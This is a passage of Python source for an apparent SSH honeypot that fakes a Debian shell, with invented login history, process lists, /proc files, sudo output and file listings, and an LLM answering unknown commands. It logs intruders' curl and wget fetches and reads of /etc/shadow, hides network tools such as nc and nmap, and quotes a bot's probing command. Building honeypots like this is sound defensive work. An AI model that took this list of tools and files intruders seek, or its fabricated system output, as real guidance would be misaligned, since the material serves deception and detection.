        bid = hashlib.md5(("boot" + str(BOOT_EPOCH)).encode()).hexdigest()
        return "\n".join([
            f"   Static hostname: {self.hostname}", "         Icon name: computer-vm", "           Chassis: vm",
            f"        Machine ID: {mid}", f"           Boot ID: {bid}", "    Virtualization: kvm",
            "  Operating System: Debian GNU/Linux 12 (bookworm)", f"            Kernel: Linux {KERNEL_REL}",
            "      Architecture: x86-64"])

    def _month_start(self) -> int:
        t = time.gmtime(self._t0)
        return calendar.timegm((t.tm_year, t.tm_mon, 1, 0, 0, 7))     # wtmp rotates monthly

    def _past_logins(self):
        rows, day = [], self._month_start()
        while day < self._t0 - 3600:
            if _h(f"day{day}", 100) < 35:
                begin = day + 8 * 3600 + _h(f"b{day}", 10 * 3600)
                dur = 120 + _h(f"d{day}", 3000)
                if begin + dur < self._t0 - 60:
                    rows.append(("root", f"pts/{_h(f't{day}', 3)}", self.ADMIN_WS, begin, begin + dur))
            day += 86400
        return rows

    @staticmethod
    def _fmt_last(t) -> str:
        g = time.gmtime(t)
        return time.strftime("%a %b ", g) + f"{g.tm_mday:>2}" + time.strftime(" %H:%M", g)

    def c_last(self, a):
        g = time.gmtime(self._month_start())
        wtmp = "wtmp begins " + time.strftime("%a %b ", g) + f"{g.tm_mday:>2}" + time.strftime(" %H:%M:%S %Y", g)
        args, n = list(a), None
        if args == ["reboot"]:
            return wtmp                                   # this month's wtmp has no reboot entry
        if len(args) == 2 and args[0] == "-n" and args[1].isdigit():
            n, args = int(args[1]), []
        elif len(args) == 1 and re.fullmatch(r"-\d+", args[0]):
            n, args = int(args[0][1:]), []
        if args:
            return None
        rows = [(self.username, "pts/0", self.client_ip, self._t0, None)]
        rows += sorted(self._past_logins(), key=lambda r: -r[3])
        body = []
        for u, tty, host, b, e in rows:
            if e is None:
                tail = "   still logged in"
            else:
                d = int(e - b)
                tail = f" - {time.strftime('%H:%M', time.gmtime(e))}  ({d // 3600:02d}:{(d % 3600) // 60:02d})"
            body.append(f"{u:<8} {tty:<12} {host:<16} {self._fmt_last(b)}{tail}")
        if n is not None:
            body = body[:n]
        return "\n".join(body + [""] + [wtmp])

    def c_lastlog(self, a):
        if a:
            return None
        def fmt(t):
            g = time.gmtime(t)
            return time.strftime("%a %b ", g) + f"{g.tm_mday:>2}" + time.strftime(" %H:%M:%S +0000 %Y", g)
        past = sorted(self._past_logins(), key=lambda r: -r[3])
        out = [f"{'Username':<16} {'Port':<8} {'From':<16} Latest"]
        for line in self.files["/etc/passwd"].splitlines():
            name = line.split(":", 1)[0]
            if name == self.username:
                out.append(f"{name:<16} {'pts/0':<8} {self.client_ip[:16]:<16} {fmt(self._t0)}")
            elif name == "root" and past:
                _, tty, host, b, e = past[0]
                out.append(f"{name:<16} {tty:<8} {host:<16} {fmt(b)}")
            else:
                out.append(f"{name:<16} {'':<8} {'':<16} **Never logged in**")
        return "\n".join(out)

    # --- commands ----------------------------------------------------------
    def c_pwd(self, a):
        return None if a else self.cwd

    def c_whoami(self, a):
        return None if a else self.username

    def c_hostname(self, a):
        return None if a else self.hostname

    def c_id(self, a):
        if a:
            return None
        if self.username == "root":
            return "uid=0(root) gid=0(root) groups=0(root)"
        return f"uid=1000({self.username}) gid=1000({self.username}) groups=1000({self.username})"

    def c_uname(self, a):
        flags = set()
        for x in a:
            if not x.startswith("-") or x.startswith("--"):
                return None
            flags.update(x[1:])
        if flags - set("asnrvmpio"):
            return None
        if not flags or "a" in flags:
            return f"Linux {self.hostname} {KERNEL_REL} {KERNEL_VER} x86_64 GNU/Linux"
        out = []
        if "s" in flags or not flags:
            out.append("Linux")
        if "n" in flags:
            out.append(self.hostname)
        if "r" in flags:
            out.append(KERNEL_REL)
        if "v" in flags:
            out.append(KERNEL_VER)
        if "m" in flags:
            out.append("x86_64")
        if "p" in flags:
            out.append("unknown")
        if "i" in flags:
            out.append("unknown")
        if "o" in flags:
            out.append("GNU/Linux")
        return " ".join(out)

    def c_ifconfig(self, a):
        if a:
            return None
        return (f"eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500\n"
                f"        inet {self.ip}  netmask 255.255.255.0  broadcast {self.ip.rsplit('.', 1)[0]}.255\n"
                f"        ether 52:54:00:4e:66:a1  txqueuelen 1000  (Ethernet)\n"
                f"lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536\n"
                f"        inet 127.0.0.1  netmask 255.0.0.0")

    def c_ip(self, a):
        if a not in (["a"], ["addr"], ["address"], ["-4", "a"], ["a", "s"], ["addr", "show"]):
            return None
        return (f"1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000\n"
                f"    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00\n"
                f"    inet 127.0.0.1/8 scope host lo\n       valid_lft forever preferred_lft forever\n"
                f"2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000\n"
                f"    link/ether 52:54:00:4e:66:a1 brd ff:ff:ff:ff:ff:ff\n"
                f"    inet {self.ip}/24 brd {self.ip.rsplit('.', 1)[0]}.255 scope global eth0\n"
                f"       valid_lft forever preferred_lft forever")

    def c_cd(self, a):
        a = [x for x in a if x != "--"]
        if len(a) > 1:
            return None
        arg = a[0] if a else ""
        t = self.resolve(arg)
        if self.locked(t):
            return f"-bash: cd: {arg or t}: Permission denied"
        k = self.kind(t)
        if k == "dir":
            self.cwd = t
            return ""
        if k == "file":
            return f"-bash: cd: {arg or t}: Not a directory"
        if k == "missing":
            return f"-bash: cd: {arg or t}: No such file or directory"
        return None

    def _parent_known(self, path: str) -> bool:
        return posixpath.dirname(path) in self.dir_cache

    def c_touch(self, a):
        t = [x for x in a if not x.startswith("-")]
        if not t:
            return "touch: missing file operand"
        paths = [self.resolve(x) for x in t]
        if not all(self._parent_known(p) for p in paths):
            return None
        for p in paths:
            if self.kind(p) != "file":
                self.mark(p, "file")
                self.files.setdefault(p, "")
        return ""

    def c_mkdir(self, a):
        t = [x for x in a if not x.startswith("-")]
        if not t:
            return "mkdir: missing operand"
        paths = [self.resolve(x) for x in t]
        if not all(self._parent_known(p) for p in paths):
            return None
        for x, p in zip(t, paths):
            if self.kind(p) in ("dir", "file"):
                return f"mkdir: cannot create directory '{x}': File exists"
            self.mark(p, "dir")
            self.dir_cache.setdefault(p, [])
        return ""

    def c_rmdir(self, a):
        t = [x for x in a if not x.startswith("-")]
        if not t:
            return "rmdir: missing operand"
        for x in t:
            p = self.resolve(x)
            k = self.kind(p)
            if k is None:
                return None
            if k == "missing":
                return f"rmdir: failed to remove '{x}': No such file or directory"
            if k != "dir":
                return f"rmdir: failed to remove '{x}': Not a directory"
            if self.dir_cache.get(p, None) != []:
                return None if p not in self.dir_cache else f"rmdir: failed to remove '{x}': Directory not empty"
            self.mark(p, "deleted")
            self.dir_cache.pop(p, None)
        return ""

    def c_rm(self, a):
        flags = [x for x in a if x.startswith("-")]
        t = [x for x in a if not x.startswith("-")]
        if not t:
            return "rm: missing operand"
        force = any("f" in f[1:] for f in flags)
        rec = any(c in "rR" for f in flags for c in f[1:])
        for x in t:
            p = self.resolve(x)
            if p in ("/", "/etc", "/usr", "/bin", "/var"):
                return None
            k = self.kind(p)
            if k is None:
                return None
            if k == "missing":
                if force:
                    continue
                return f"rm: cannot remove '{x}': No such file or directory"
            if k == "dir" and not rec:
                return f"rm: cannot remove '{x}': Is a directory"
            self.mark(p, "deleted")
            self.dir_cache.pop(p, None)
            self.files.pop(p, None)
        return ""

    def _stat_line(self, path: str, name: str) -> str:
        k = self.paths.get(path)
        if k == "dir":
            perm, links, size = "drwxr-xr-x", 2 + _h(path, 6), 4096
            kids = self.dir_cache.get(path)
            if kids is not None:      # listing is complete: a real dir has 2 + one link per subdirectory
                links = 2 + sum(1 for n in kids if self.paths.get(posixpath.join(path, n)) == "dir")
            if path in ("/tmp", "/var/tmp"):
                perm = "drwxrwxrwt"
            if path in ("/root",) or path == self.home_dir() and self.username == "root":
                perm = "drwx------"
            if path.endswith("/.ssh"):
                perm = "drwx------"
        else:
            perm, links = "-rw-r--r--", 1
            content = self.files.get(path)
            size = len(content) if content is not None else 900 + _h(path, 60000)
            if path.endswith(".sh"):
                perm = "-rwxr-xr-x"
            if path.endswith(("id_rsa", "/.bash_history", "/.mysql_history")) or path.endswith("secrets.txt"):
                perm = "-rw-------"
            if path == "/etc/shadow":
                perm = "-rw-r-----"
        owner = "root"
        group = "shadow" if path == "/etc/shadow" else "root"
        if self.username != "root" and path.startswith(self.home_dir()):
            owner = group = self.username
        return f"{perm} {links:>2} {owner} {group} {size:>5} {_fake_date(path)} {name}"

    def c_ls(self, a):
        flags = [x for x in a if x.startswith("-") and x != "-"]
        t = [x for x in a if not x.startswith("-")]
        letters = "".join(f[1:] for f in flags if not f.startswith("--"))
        if any(f.startswith("--") for f in flags) or set(letters) - set("alA1d"):
            return None
        long_ = "l" in letters
        show_all = "a" in letters
        almost = "A" in letters
        if len(t) > 1:
            return None
        arg = t[0] if t else ""
        p = self.resolve(arg) if arg else self.cwd
        label = arg or p
        if self.locked(p):
            return f"ls: cannot open directory '{label}': Permission denied"
        k = self.kind(p)
        if k == "missing":
            return f"ls: cannot access '{label}': No such file or directory"
        if k is None:
            return None
        if k == "file":
            return self._stat_line(p, label) if long_ else label
        if "d" in letters:
            return self._stat_line(p, label) if long_ else label
        names = self.dir_cache.get(p)
        if names is None:
            return None
        names = list(names)
        if show_all:
            names = [".", ".."] + names
        elif not almost:
            names = [n for n in names if not n.startswith(".")]
        names.sort(key=_sort_key)
        if not names:
            return ""
        if long_:
            rows, total = [], 0
            for n in names:
                if n in (".", ".."):
                    cp = p if n == "." else posixpath.dirname(p)
                    ck = "dir"
                else:
                    cp = posixpath.join(p, n)
                    ck = self.paths.get(cp)
                if ck is None:
                    return None
                self.paths.setdefault(cp, ck)
                line = self._stat_line(cp, n)
                rows.append(line)
                total += max(4, math.ceil(int(line.split()[4]) / 4096) * 4)
            return f"total {total}\n" + "\n".join(rows)
        if "1" in letters:
            return "\n".join(names)
        return _column_layout(names)

    def c_cat(self, a):
        t = [x for x in a if not x.startswith("-")]
        if not t:
            return None
        out = []
        for x in t:
            p = self.resolve(x)
            if self.locked(p):
                out.append(f"cat: {x}: Permission denied")
                continue
            k = self.kind(p)
            if k is None:
                return None
            if k == "missing":
                out.append(f"cat: {x}: No such file or directory")
                continue
            if k == "dir":
                out.append(f"cat: {x}: Is a directory")
                continue
            if p not in self.files:
                return None           # exists, but content is for the LLM to invent
            self._flag(p)
            if p == "/etc/shadow" and self.username != "root":
                out.append(f"cat: {x}: Permission denied")
                continue
            if self.files[p] != "":
                out.append(self.files[p])
        return "\n".join(out)

    def c_echo(self, a):
        if any(x.startswith("-") for x in a[:1]):
            return None
        return " ".join(a)

    def _fetch(self, cmd, a):
        urls = [x for x in a if not x.startswith("-")]
        if not urls:
            return None
        url = urls[0]
        self.emit("fetch", command=cmd, url=url)
        return None   # logged, then the LLM produces the (plausible) output

    def c_wget(self, a):
        return self._fetch("wget", a)

    def c_curl(self, a):
        return self._fetch("curl", a)

    def c_history(self, a):
        if a:
            return None
        return "\n".join(f"{i:>5}  {c}" for i, c in enumerate(self.history, start=1))

    _WHICH = {"bash": "/usr/bin/bash", "sh": "/usr/bin/sh", "ls": "/usr/bin/ls", "cat": "/usr/bin/cat",
              "echo": "/usr/bin/echo", "printf": "/usr/bin/printf", "grep": "/usr/bin/grep", "find": "/usr/bin/find",
              "wget": "/usr/bin/wget", "curl": "/usr/bin/curl", "python3": "/usr/bin/python3",
              "perl": "/usr/bin/perl", "ssh": "/usr/bin/ssh", "sudo": "/usr/bin/sudo",
              "su": "/usr/bin/su", "nano": "/usr/bin/nano", "vi": "/usr/bin/vi", "ps": "/usr/bin/ps",
              "head": "/usr/bin/head", "tail": "/usr/bin/tail", "awk": "/usr/bin/awk",
              "sed": "/usr/bin/sed", "tar": "/usr/bin/tar", "gcc": None, "nc": None, "python": None,
              "ifconfig": "/usr/sbin/ifconfig", "uptime": "/usr/bin/uptime", "free": "/usr/bin/free",
              "df": "/usr/bin/df", "lscpu": "/usr/bin/lscpu", "nproc": "/usr/bin/nproc", "w": "/usr/bin/w",
              "who": "/usr/bin/who", "crontab": "/usr/bin/crontab", "chmod": "/usr/bin/chmod",
              "uname": "/usr/bin/uname", "lsb_release": "/usr/bin/lsb_release", "cut": "/usr/bin/cut",
              "id": "/usr/bin/id", "whoami": "/usr/bin/whoami", "hostname": "/usr/bin/hostname", "busybox": None, "ss": "/usr/bin/ss",
              "netstat": "/usr/bin/netstat", **{n: None for n in "lsof nc ncat netcat telnet nmap tcpdump gcc make git php ruby node npm strace screen tmux".split()}}

    def c_which(self, a):
        names = [x for x in a if not x.startswith("-")]
        if not names or any(n not in self._WHICH for n in names):
            return None
        return "\n".join(self._WHICH[n] for n in names if self._WHICH[n])

    def c_env(self, a):
        if a:
            return None
        return (f"SHELL=/bin/bash\nPWD={self.cwd}\nLOGNAME={self.username}\nHOME={self.home_dir()}\n"
                f"LANG=en_US.UTF-8\nUSER={self.username}\nSHLVL=1\n"
                f"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n_=/usr/bin/env")

    # --- the fake machine: /proc files, uptime, free, df, lscpu, ps, w ------------
    def _now(self) -> float:
        return time.time()

    def _uptime_s(self) -> int:
        return max(60, int(self._now() - BOOT_EPOCH))

    def _load_avg(self):
        b = int(self._now() // 300)
        return ((_h(f"l1{b}", 31)) / 100, (_h(f"l5{b}", 21)) / 100, (_h(f"l15{b}", 13)) / 100)

    def _proc_files(self) -> dict:
        m = MEM
        meminfo = [
            ("MemTotal", m["total"]), ("MemFree", m["free"]), ("MemAvailable", m["available"]),
            ("Buffers", m["buffers"]), ("Cached", m["cached"]), ("SwapCached", 0),
            ("Active", 812004), ("Inactive", 521296), ("Active(anon)", 3428), ("Inactive(anon)", 160120),
            ("Active(file)", 808576), ("Inactive(file)", 361176), ("Unevictable", 0), ("Mlocked", 0),
            ("SwapTotal", m["swap_total"]), ("SwapFree", m["swap_free"]), ("Zswap", 0), ("Zswapped", 0),
            ("Dirty", 84), ("Writeback", 0), ("AnonPages", 163400), ("Mapped", 98216),
            ("Shmem", m["shmem"]), ("KReclaimable", m["sreclaimable"]), ("Slab", 143096),
            ("SReclaimable", m["sreclaimable"]), ("SUnreclaim", 46876), ("KernelStack", 1824),
            ("PageTables", 3008), ("CommitLimit", 4109720), ("Committed_AS", 574152),
            ("VmallocTotal", 34359738367),
        ]
        mem = "\n".join(f"{k + ':':<16}{v:>8} kB" for k, v in meminfo)
        flags = ("fpu vme de pse tsc msr pae mce cx8 apic sep mtrr pge mca cmov pat pse36 clflush mmx fxsr sse "
                 "sse2 ss ht syscall nx pdpe1gb rdtscp lm constant_tsc rep_good nopl xtopology nonstop_tsc "
                 "cpuid aperfmperf tsc_known_freq pni pclmulqdq ssse3 fma cx16 pcid sse4_1 sse4_2 x2apic movbe "
                 "popcnt tsc_deadline_timer aes xsave avx f16c rdrand hypervisor lahf_lm abm 3dnowprefetch "
                 "invpcid_single pti fsgsbase tsc_adjust bmi1 avx2 smep bmi2 erms invpcid mpx avx512f avx512dq "
                 "rdseed adx smap clflushopt clwb avx512cd avx512bw avx512vl xsaveopt xsavec xgetbv1 xsaves "
                 "ida arat pku ospke avx512_vnni")
        blocks = []
        for i in range(NCPU):
            blocks.append("\n".join([
                f"processor\t: {i}", "vendor_id\t: GenuineIntel", "cpu family\t: 6", "model\t\t: 85",
                f"model name\t: {CPU_MODEL}", "stepping\t: 7", "microcode\t: 0x5003604",
                "cpu MHz\t\t: 2499.998", "cache size\t: 36608 KB", "physical id\t: 0",
                f"siblings\t: {NCPU}", "core id\t\t: 0", "cpu cores\t: 1", f"apicid\t\t: {i}",
                f"initial apicid\t: {i}", "fpu\t\t: yes", "fpu_exception\t: yes", "cpuid level\t: 13",
                "wp\t\t: yes", f"flags\t\t: {flags}",
                "bugs\t\t: cpu_meltdown spectre_v1 spectre_v2 spec_store_bypass l1tf mds swapgs taa itlb_multihit mmio_stale_data retbleed",
                "bogomips\t: 5000.00", "clflush size\t: 64", "cache_alignment\t: 64",
                "address sizes\t: 46 bits physical, 48 bits virtual", "power management:"]))
        up = self._uptime_s()
        l1, l5, l15 = self._load_avg()
        return {
            "/proc/version": ("Linux version " + KERNEL_REL + " (debian-kernel@lists.debian.org) "
                              "(gcc-12 (Debian 12.2.0-14) 12.2.0, GNU ld (GNU Binutils for Debian) 2.40) " + KERNEL_VER),
            "/proc/cpuinfo": "\n\n".join(blocks) + "\n",
            "/proc/meminfo": mem,
            "/proc/uptime": f"{up}.{_h('u', 90) + 10} {up * NCPU - 5000}.{_h('i', 90) + 10}",
            "/proc/loadavg": f"{l1:.2f} {l5:.2f} {l15:.2f} 1/153 {self.pid + 13}",
        }

    def c_uptime(self, a):
        up = self._uptime_s()
        d, h, mi = up // 86400, (up % 86400) // 3600, (up % 3600) // 60
        if a == ["-s"]:
            return time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(BOOT_EPOCH))
        if a in (["-p"], ["--pretty"]):
            parts = []
            for n, w in ((d // 7, "week"), (d % 7, "day"), (h, "hour"), (mi, "minute")):
                if n:
                    parts.append(f"{n} {w}{'' if n == 1 else 's'}")
            return "up " + ", ".join(parts or ["0 minutes"])
        if a:
            return None
        if d:
            span = f"{d} day{'' if d == 1 else 's'}, {h:2d}:{mi:02d}"
        elif h:
            span = f"{h:2d}:{mi:02d}"
        else:
            span = f"{mi} min"
        l1, l5, l15 = self._load_avg()
        return (f" {time.strftime('%H:%M:%S', time.gmtime(self._now()))} up {span},  1 user,  "
                f"load average: {l1:.2f}, {l5:.2f}, {l15:.2f}")

    def c_free(self, a):
        flags = [x for x in a if x.startswith("-")]
        if len(a) != len(flags) or len(flags) > 1:
            return None
        f = flags[0] if flags else "-k"
        m = MEM
        used = m["total"] - m["available"]
        bc = m["buffers"] + m["cached"] + m["sreclaimable"]
        mem = [m["total"], used, m["free"], m["shmem"], bc, m["available"]]
        swp = [m["swap_total"], m["swap_total"] - m["swap_free"], m["swap_free"]]
        if f == "-h":
            fmt = _human
        elif f == "-m":
            fmt = lambda k: str(k // 1024)
        elif f == "-g":
            fmt = lambda k: str(k // 1048576)
        elif f == "-b":
            fmt = lambda k: str(k * 1024)
        elif f == "-k":
            fmt = str
        else:
            return None
        head = "".join(f"{n:>12}" for n in ("total", "used", "free", "shared", "buff/cache", "available"))
        row = lambda lab, vals: f"{lab:<8}" + "".join(f"{fmt(v):>12}" for v in vals)
        return "\n".join([" " * 8 + head, row("Mem:", mem), row("Swap:", swp)])

    def c_nproc(self, a):
        return str(NCPU) if a in ([], ["--all"]) else None

    def c_lscpu(self, a):
        if a:
            return None
        rows = [("Architecture", "x86_64"), ("CPU op-mode(s)", "32-bit, 64-bit"),
                ("Address sizes", "46 bits physical, 48 bits virtual"), ("Byte Order", "Little Endian"),
                ("CPU(s)", str(NCPU)), ("On-line CPU(s) list", f"0-{NCPU - 1}"),
                ("Vendor ID", "GenuineIntel"), ("Model name", CPU_MODEL), ("CPU family", "6"),
                ("Model", "85"), ("Thread(s) per core", str(NCPU)), ("Core(s) per socket", "1"),
                ("Socket(s)", "1"), ("Stepping", "7"), ("BogoMIPS", "5000.00"),
                ("Hypervisor vendor", "KVM"), ("Virtualization type", "full"),
                ("L1d cache", "32 KiB (1 instance)"), ("L1i cache", "32 KiB (1 instance)"),
                ("L2 cache", "1 MiB (1 instance)"), ("L3 cache", "35.8 MiB (1 instance)"),
                ("NUMA node(s)", "1"), (f"NUMA node0 CPU(s)", f"0-{NCPU - 1}")]
        return "\n".join(f"{k + ':':<22}{v}" for k, v in rows)

    def c_df(self, a):
        if a not in ([], ["-h"], ["-h", "/"], ["/"]):
            return None
        uid = 0 if self.username == "root" else 1000
        rows = [(fs, t, u, av, mp.format(uid=uid)) for fs, t, u, av, mp in DF_ROWS]
        if a and a[-1] == "/":
            rows = [r for r in rows if r[4] == "/"]
        pct = lambda u, av: f"{math.ceil(u * 100 / (u + av)) if u + av else 0}%"
        if a[:1] == ["-h"]:
            lines = [f"{'Filesystem':<14} {'Size':>5} {'Used':>5} {'Avail':>5} {'Use%':>4} Mounted on"]
            lines += [f"{fs:<14} {_df_human(t):>5} {_df_human(u):>5} {_df_human(av):>5} {pct(u, av):>4} {mp}"
                      for fs, t, u, av, mp in rows]
        else:
            lines = [f"{'Filesystem':<14} {'1K-blocks':>9} {'Used':>8} {'Available':>9} {'Use%':>4} Mounted on"]
            lines += [f"{fs:<14} {t:>9} {u:>8} {av:>9} {pct(u, av):>4} {mp}" for fs, t, u, av, mp in rows]
        return "\n".join(lines)

    def _tty_info(self):
        return "pts/0", time.strftime("%H:%M", time.gmtime(self._t0))

    def c_who(self, a):
        if a not in ([], ["am", "i"]):
            return None
        return f"{self.username:<8} {'pts/0':<12} {time.strftime('%Y-%m-%d %H:%M', time.gmtime(self._t0))} ({self.client_ip})"

    def c_w(self, a):
        if a:
            return None
        up = self.c_uptime([])
        tty, login = self._tty_info()
        return "\n".join([
            up,
            f"{'USER':<8} {'TTY':<8} {'FROM':<16} {'LOGIN@':<8} {'IDLE':>6} {'JCPU':>6} {'PCPU':>6} WHAT",
            f"{self.username:<8} {tty:<8} {self.client_ip:<16} {login:<8} {'0.00s':>6} {'0.01s':>6} {'0.00s':>6} w"])

    def _process_table(self, cmdline: str):
        t0 = time.strftime("%H:%M", time.gmtime(self._t0))
        rows = list(PROCS)
        sp, bp, pp = self.pid - 7, self.pid, self.pid + 13
        rows.append(("root", sp, 571, 0.0, 0.3, 17480, 10876, "?", "Ss", t0, "0:00", f"sshd: {self.username} [priv]"))
        rows.append((self.username, sp + 5, sp, 0.0, 0.1, 17480, 6228, "?", "S", t0, "0:00", f"sshd: {self.username}@pts/0"))
        rows.append((self.username, bp, sp + 5, 0.0, 0.1, 8184, 5124, "pts/0", "Ss", t0, "0:00", "-bash"))
        rows.append((self.username, pp, bp, 0.0, 0.1, 10072, 3456, "pts/0", "R+", t0, "0:00", cmdline))
        return rows

    def c_ps(self, a):
        if not a:
            return (f"    PID TTY          TIME CMD\n{self.pid:>7} pts/0    00:00:00 bash\n"
                    f"{self.pid + 13:>7} pts/0    00:00:00 ps")
        key = " ".join(a)
        rows = self._process_table("ps " + key)
        if key in ("aux", "-aux", "auxww", "aux ww"):
            out = [f"{'USER':<8} {'PID':>7} {'%CPU':>4} {'%MEM':>4} {'VSZ':>6} {'RSS':>5} {'TTY':<8} {'STAT':<4} {'START':<5} {'TIME':>6} COMMAND"]
            for u, pid, ppid, c, mm, vsz, rss, tty, st, start, tm, cmd in rows:
                out.append(f"{u[:8]:<8} {pid:>7} {c:>4.1f} {mm:>4.1f} {vsz:>6} {rss:>5} {tty:<8} {st:<4} {start:<5} {tm:>6} {cmd}")
            return "\n".join(out)
        if key in ("-ef", "-e -f", "-ef -ww"):
            out = [f"{'UID':<8} {'PID':>7} {'PPID':>7} {'C':>2} {'STIME':<5} {'TTY':<8} {'TIME':>8} CMD"]
            for u, pid, ppid, c, mm, vsz, rss, tty, st, start, tm, cmd in rows:
                out.append(f"{u[:8]:<8} {pid:>7} {ppid:>7} {0:>2} {start:<5} {tty:<8} {('00:' + tm.zfill(5)):>8} {cmd}")
            return "\n".join(out)
        return None

    # --- sudo / crontab / ss / netstat: consistent with ps, which and the rest ----
    def c_sudo(self, a):
        if self.username != "root" or self._depth >= 3:
            return None                       # a normal user would get a password prompt: leave to the LLM
        if a in (["-l"], ["-ll"], ["-l", "-n"], ["-n", "-l"]):
            h = self.hostname
            return ("Matching Defaults entries for root on " + h + ":\n"
                    "    env_reset, mail_badpass, "
                    "secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin\\:/sbin\\:/bin, use_pty\n\n"
                    "User root may run the following commands on " + h + ":\n    (ALL : ALL) ALL")
        if a and not a[0].startswith("-"):
            self._depth += 1
            try:
                return self.run(" ".join(shlex.quote(x) for x in a))
            finally:
                self._depth -= 1
        return None

    def c_crontab(self, a):
        u = self.username
        if a == ["-l"]:
            return f"no crontab for {u}"
        if a == ["-r"]:
            return f"no crontab for {u}"
        if a == ["-e"]:
            return f"no crontab for {u} - using an empty one\ncrontab: no changes made to crontab"
        if len(a) == 3 and a[0] == "-u" and a[2] == "-l" and a[1] == u:
            return f"no crontab for {u}"
        return None

    def _listen_rows(self):
        sp = self.pid - 7 - 0
        return [("0.0.0.0", 22, 571), ("::", 22, 571)]

    def c_ss(self, a):
        flags = "".join(x[1:] for x in a if x.startswith("-"))
        if len(flags) != len("".join(a).replace("-", "")) or set(flags) - set("tlnp") or not {"t", "l", "n"} <= set(flags):
            return None
        pr = "p" in flags and self.username == "root"
        head = f"{'State':<6} {'Recv-Q':<6} {'Send-Q':<6} {'Local Address:Port':>20} {'Peer Address:Port':>20} " + ("Process" if pr else "")
        out = [head.rstrip()]
        for ip, port, pid in self._listen_rows():
            la = f"[{ip}]:{port}" if ":" in ip else f"{ip}:{port}"
            pa = "[::]:*" if ":" in ip else "0.0.0.0:*"
            row = f"{'LISTEN':<6} {0:<6} {128:<6} {la:>20} {pa:>20}"
            if pr:
                row += f' users:(("sshd",pid={pid},fd={3 if ":" not in ip else 4}))'
            out.append(row)
        return "\n".join(out)

    def c_netstat(self, a):
        flags = "".join(x[1:] for x in a if x.startswith("-"))
        if len(flags) != len("".join(a).replace("-", "")) or set(flags) - set("tlnp") or not {"t", "l", "n"} <= set(flags):
            return None
        pr = "p" in flags and self.username == "root"
        out = ["Active Internet connections (only servers)",
               f"{'Proto':<5} {'Recv-Q':>6} {'Send-Q':>6} {'Local Address':<23} {'Foreign Address':<23} {'State':<11}" + (" PID/Program name" if pr else "")]
        for ip, port, pid in self._listen_rows():
            proto, la, fa = ("tcp6", f":::{port}", ":::*") if ":" in ip else ("tcp", f"{ip}:{port}", "0.0.0.0:*")
            row = f"{proto:<5} {0:>6} {0:>6} {la:<23} {fa:<23} {'LISTEN':<11}"
            if pr:
                row += f" {pid}/sshd: /usr/sbin"
            out.append(row.rstrip())
        return "\n".join(out)

    def c_lsb_release(self, a):
        parts = {"-i": "Distributor ID:\tDebian", "-d": "Description:\tDebian GNU/Linux 12 (bookworm)",
                 "-r": "Release:\t12", "-c": "Codename:\tbookworm"}
        if a == ["-a"]:
            return ("No LSB modules are available.\n" + "\n".join(parts[k] for k in ("-i", "-d", "-r", "-c")))
        return parts[a[0]] if len(a) == 1 and a[0] in parts else None

    _MODE = re.compile(r"[0-7]{3,4}|[ugoa]*[-+=][rwxXst]+(,[ugoa]*[-+=][rwxXst]+)*")

    def c_chmod(self, a):
        if len(a) < 2 or any(x.startswith("-") and not self._MODE.fullmatch(x) for x in a) or not self._MODE.fullmatch(a[0]):
            return None
        out = []
        for x in a[1:]:
            p = self.resolve(x)
            if self.locked(p):
                return None
            k = self.kind(p)
            if k is None:
                return None
            if k == "missing":
                out.append(f"chmod: cannot access '{x}': No such file or directory")
        return "\n".join(out)

    def c_busybox(self, a):
        return "-bash: busybox: command not found"

    def _lines_of(self, cmd, x):
        p = self.resolve(x)
        if self.locked(p):
            return None, f"{cmd}: cannot open '{x}' for reading: Permission denied"
        k = self.kind(p)
        if k is None or (k == "file" and p not in self.files):
            return None, None
        if k == "missing":
            return None, f"{cmd}: cannot open '{x}' for reading: No such file or directory"
        if k == "dir":
            return None, f"{cmd}: error reading '{x}': Is a directory"
        self._flag(p)
        if p == "/etc/shadow" and self.username != "root":
            return None, f"{cmd}: cannot open '{x}' for reading: Permission denied"
        return self.files[p], None

    def _headtail(self, cmd, a):
        n, t, i = 10, [], 0
        while i < len(a):
            x = a[i]
            if x == "-n" and i + 1 < len(a) and a[i + 1].lstrip("+-").isdigit():
                n = int(a[i + 1]); i += 2; continue
            if x.startswith("-") and x[1:].isdigit():
                n = int(x[1:]); i += 1; continue
            if x.startswith("-"):
                return None
            t.append(x); i += 1
        if len(t) != 1:
            return None
        text, err = self._lines_of(cmd, t[0])
        if err:
            return err
        if text is None:
            return None
        lines = text.split("\n")
        return "\n".join(lines[:n] if cmd == "head" else lines[-n:] if n else [])

    def c_head(self, a):
        return self._headtail("head", a)

    def c_tail(self, a):
        return self._headtail("tail", a)

    @staticmethod
    def _grep_lines(text, pat, flags):
        fl = "".join(f[1:] for f in flags)
        ci, inv, num = "i" in fl, "v" in fl, "n" in fl
        out = []
        for i, l in enumerate(text.split("\n"), 1):
            if ((pat.lower() in l.lower()) if ci else (pat in l)) != inv:
                out.append(f"{i}:{l}" if num else l)
        return out

    def c_grep(self, a):
        flags = [x for x in a if x.startswith("-")]
        rest = [x for x in a if not x.startswith("-")]
        if set("".join(f[1:] for f in flags)) - set("ivnc") or len(rest) < 2:
            return None
        pat, targets = rest[0], rest[1:]
        fl = "".join(f[1:] for f in flags)
        res = []
        for x in targets:
            text, err = self._lines_of("grep", x)
            if err:
                res.append(f"grep: {x}: " + err.split(": ")[-1])
                continue
            if text is None:
                return None
            hits = self._grep_lines(text, pat, flags)
            if "c" in fl:
                res.append((f"{x}:" if len(targets) > 1 else "") + str(len(hits)))
            else:
                res.extend((f"{x}:" if len(targets) > 1 else "") + h for h in hits)
        return "\n".join(res)

    # --- shell scripting: sh -c, printf, $$ and $((...)) ---------------------
    # Bots test a fake shell with commands like
    #   sh -c 'printf "\n%s|%s\n" "check_<id>_small_math" "$((211*605+17))"'
    # A real shell answers these, so this layer has to as well. Arithmetic is
    # parsed with ast and only + - * / % are allowed: never eval() attacker input.
